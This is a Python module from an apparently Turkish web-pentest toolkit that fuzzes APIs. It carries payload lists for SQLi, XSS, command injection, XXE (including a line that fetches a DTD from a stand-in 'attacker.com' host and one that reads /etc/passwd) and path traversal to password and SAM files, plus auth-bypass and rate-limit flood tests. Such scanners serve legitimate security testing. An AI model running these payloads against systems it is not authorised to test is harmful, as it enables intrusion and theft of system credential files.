#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
API Fuzzing & Zafiyet Testi
- Otomatik API endpoint keşfi
- Parameter injection (SQLi, XSS, RCE)
- HTTP method fuzzing
- Zamanlamaya dayalı blind SQLi
- XML/JSON bomb taplakları
- GraphQL introspection
- OpenAPI/Swagger taraması
"""

import json
import time
from urllib.parse import urljoin
from core.http_client import get, post, request
from core.ui import section, hdr, ok, warn, err, info, ask, C
from core.logger import add_finding


# Fuzzing payload'ları
PAYLOADS = {
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "1' UNION SELECT NULL--",
        "admin'--",
        "' OR 'a'='a",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>",
        "\"><script>alert(String.fromCharCode(88,83,83))</script>",
    ],
    "rce": [
        "; id",
        "| id",
        "` whoami `",
        "$(whoami)",
        "&& whoami",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]>',
    ],
    "path_traversal": [
        "../etc/passwd",
        "..\\..\\windows\\system32\\config\\sam",
        "....//....//etc/passwd",
        "/var/www/html/config.php",
    ]
}

# API Endpoint patlayıcıları
API_FUZZ_PATTERNS = [
    "/api/v1/", "/api/v2/", "/api/",
    "/rest/", "/graphql", "/rpc", "/service/",
    "/admin/", "/user/", "/product/", "/order/",
    "/search", "/login", "/register", "/profile"
]


def discover_api_endpoints(base_url):
    """API endpoint'lerini keşfet."""
    found = []
    
    for pattern in API_FUZZ_PATTERNS:
        test_url = urljoin(base_url, pattern)
        try:
            r = get(test_url, timeout=5, verify=False, allow_redirects=False)
            if r.status_code in [200, 201, 400, 401, 403, 404]:
                found.append((test_url, r.status_code))
                info(f"Endpoint: {test_url} ({r.status_code})")
        except Exception:
            pass
    
    return found


def fuzz_parameters(url, payload_type="sqli", method="GET"):
    """Parametreleri fuzz et."""
    vulnerabilities = []
    payloads = PAYLOADS.get(payload_type, [])
    
    for payload in payloads:
        try:
            if method == "GET":
                # Query parameter fuzzing
                test_url = f"{url}?param={payload}"
                r = get(test_url, timeout=5, verify=False)
            else:
                # POST body fuzzing
                data = {"param": payload}
                r = post(url, json=data, timeout=5, verify=False)
            
            # Zafiyet işaretleri kontrol et
            if detect_vulnerability(r.text, payload_type):
                vulnerabilities.append({
                    "url": url,
                    "type": payload_type,
                    "payload": payload,
                    "status": r.status_code
                })
        except Exception:
            pass
    
    return vulnerabilities


def detect_vulnerability(response_text, vuln_type):
    """Zafiyet işaretlerini tespit et."""
    indicators = {
        "sqli": ["syntax", "mysql", "warning", "sql", "orm", "mariadb", "unexpected", "error in"],
        "xss": ["<script>alert", "onerror=", "onclick=", "javascript:"],
        "rce": ["uid=", "gid=", "root", "www-data", "permission denied"],
        "xxe": ["root:", "bin/bash", "/etc/passwd"],
        "path_traversal": ["root:", "windows", "system32"],
    }
    
    indicators_list = indicators.get(vuln_type, [])
    return any(indicator.lower() in response_text.lower() for indicator in indicators_list)


def test_http_methods(base_url):
    """HTTP method'ları test et."""
    methods = ["OPTIONS", "GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "TRACE"]
    allowed = []
    
    for method in methods:
        try:
            r = request(method, base_url, timeout=3, verify=False, allow_redirects=False)
            if r.status_code != 405:
                allowed.append(method)
        except Exception:
            pass
    
    return allowed


def test_authentication_bypass(base_url):
    """Kimlik doğrulama bypass testleri."""
    bypass_payloads = [
        {"Authorization": "Bearer test"},
        {"Authorization": "Bearer eyJhbGc..."},
        {"X-API-Key": "test"},
        {"X-API-Key": "admin"},
    ]
    
    vulnerabilities = []
    
    for payload in bypass_payloads:
        try:
            r = get(base_url, headers=payload, timeout=5, verify=False)
            if r.status_code in [200, 201]:
                vulnerabilities.append({
                    "type": "Authentication Bypass",
                    "headers": payload,
                    "status": r.status_code
                })
        except Exception:
            pass
    
    return vulnerabilities


def test_rate_limiting(url, requests_count=100, delay=0.1):
    """Rate limiting'i test et."""
    blocked_count = 0
    start_time = time.time()
    
    for i in range(requests_count):
        try:
            r = get(url, timeout=3, verify=False)
            if r.status_code == 429:
                blocked_count += 1
        except Exception:
            blocked_count += 1
        
        time.sleep(delay)
    
    duration = time.time() - start_time
    
    if blocked_count > 0:
        return True, blocked_count, duration
    else:
        return False, 0, duration


def test_graphql_introspection(url):
    """GraphQL Introspection test et."""
    query = {
        "query": """
            {
                __schema {
                    types {
                        name
                        fields { name type { name } }
                    }
                }
            }
        """
    }
    
    try:
        r = post(url, json=query, timeout=10, verify=False)
        if r.status_code == 200:
            data = r.json()
            if "__schema" in str(data):
                return True, data
    except Exception:
        pass
    
    return False, None


def run_api_fuzzing_module():
    section("🐝 API FUZZING & ZAFIYET TESTİ")
    
    opts = {
        "1": "API endpoint'lerini keşfet",
        "2": "Parameter injection (SQLi/XSS/RCE)",
        "3": "HTTP method fuzzing",
        "4": "Kimlik doğrulama bypass testleri",
        "5": "Rate limiting kontrolü",
        "6": "GraphQL introspection",
        "7": "Full API Recon (Tüm testler)",
        "0": "Geri"
    }
    
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    
    ch = ask("Seçim: ")
    
    if ch == "0":
        return
    
    if ch != "6" and ch != "7":
        url = ask("API Base URL: ").strip()
        if not url:
            return
        if not url.startswith("http"):
            url = "http://" + url
    
    if ch == "1":
        hdr("API Endpoint Keşfi")
        endpoints = discover_api_endpoints(url)
        if endpoints:
            ok(f"{len(endpoints)} endpoint bulundu:")
            for ep, status in endpoints:
                print(f"  {ep} ({status})")
                add_finding(f"API Endpoint: {ep}")
        else:
            warn("Endpoint bulunamadı")
    
    elif ch == "2":
        hdr("Parameter Fuzzing")
        payload_type = ask("Zafiyet tipi (sqli/xss/rce/xxe/path_traversal) [sqli]: ") or "sqli"
        method = ask("HTTP Method (GET/POST) [GET]: ") or "GET"
        
        vulns = fuzz_parameters(url, payload_type, method)
        if vulns:
            warn(f"{len(vulns)} olası zafiyet bulundu:")
            for vuln in vulns:
                warn(f"  {vuln['type']} - {vuln['payload'][:50]}")
                add_finding(f"API {vuln['type']}: {vuln['payload']}")
        else:
            ok("Zafiyet bulunamadı")
    
    elif ch == "3":
        hdr("HTTP Method Fuzzing")
        methods = test_http_methods(url)
        if methods:
            ok(f"İzin verilen metodlar: {', '.join(methods)}")
            if any(m in ["PUT", "DELETE", "PATCH"] for m in methods):
                warn("Tehlikeli metodlar etkin olabilir!")
        else:
            err("Metodlar alınamadı")
    
    elif ch == "4":
        hdr("Kimlik Doğrulama Bypass Testleri")
        vulns = test_authentication_bypass(url)
        if vulns:
            for vuln in vulns:
                warn(f"ZAFIYET: {vuln['type']} - {vuln['headers']}")
                add_finding(f"Auth Bypass: {vuln['headers']}")
        else:
            ok("Bypass bulunamadı")
    
    elif ch == "5":
        hdr("Rate Limiting Kontrolü")
        rate_limited, blocked, duration = test_rate_limiting(url, 50, 0.05)
        if rate_limited:
            ok(f"Rate limiting var ({blocked}/50 blocked)")
        else:
            warn("Rate limiting yok - DDoS riski")
            add_finding("Rate Limiting: Yok")
    
    elif ch == "6":
        url = ask("GraphQL Endpoint URL: ").strip()
        hdr("GraphQL Introspection")
        vulnerable, schema = test_graphql_introspection(url)
        if vulnerable:
            warn("GraphQL Introspection açık!")
            if schema:
                types = schema.get("data", {}).get("__schema", {}).get("types", [])
                ok(f"{len(types)} type bulundu")
            add_finding("GraphQL Introspection: Açık")
        else:
            ok("Introspection engellendi")
    
    elif ch == "7":
        hdr("FULL API RECONNAISSANCE")
        info("1. Endpoint Keşfi...")
        endpoints = discover_api_endpoints(url)
        if endpoints:
            ok(f"{len(endpoints)} endpoint bulundu")
        
        info("2. HTTP Metodlar...")
        methods = test_http_methods(url)
        ok(f"Metodlar: {', '.join(methods)}")
        
        info("3. Parametreleri Fuzz Etme...")
        for ptype in ["sqli", "xss"]:
            vulns = fuzz_parameters(url, ptype, "GET")
            if vulns:
                warn(f"{len(vulns)} {ptype} zafiyet bulundu")
        
        info("4. Kimlik Doğrulama...")
        auth_vulns = test_authentication_bypass(url)
        if auth_vulns:
            warn(f"{len(auth_vulns)} auth zafiyet bulundu")
        
        info("5. Rate Limiting...")
        rate_limited, blocked, _ = test_rate_limiting(url, 20, 0.1)
        if rate_limited:
            ok("Rate limiting var")
        else:
            warn("Rate limiting yok")
        
        hdr("Recon Tamamlandı")
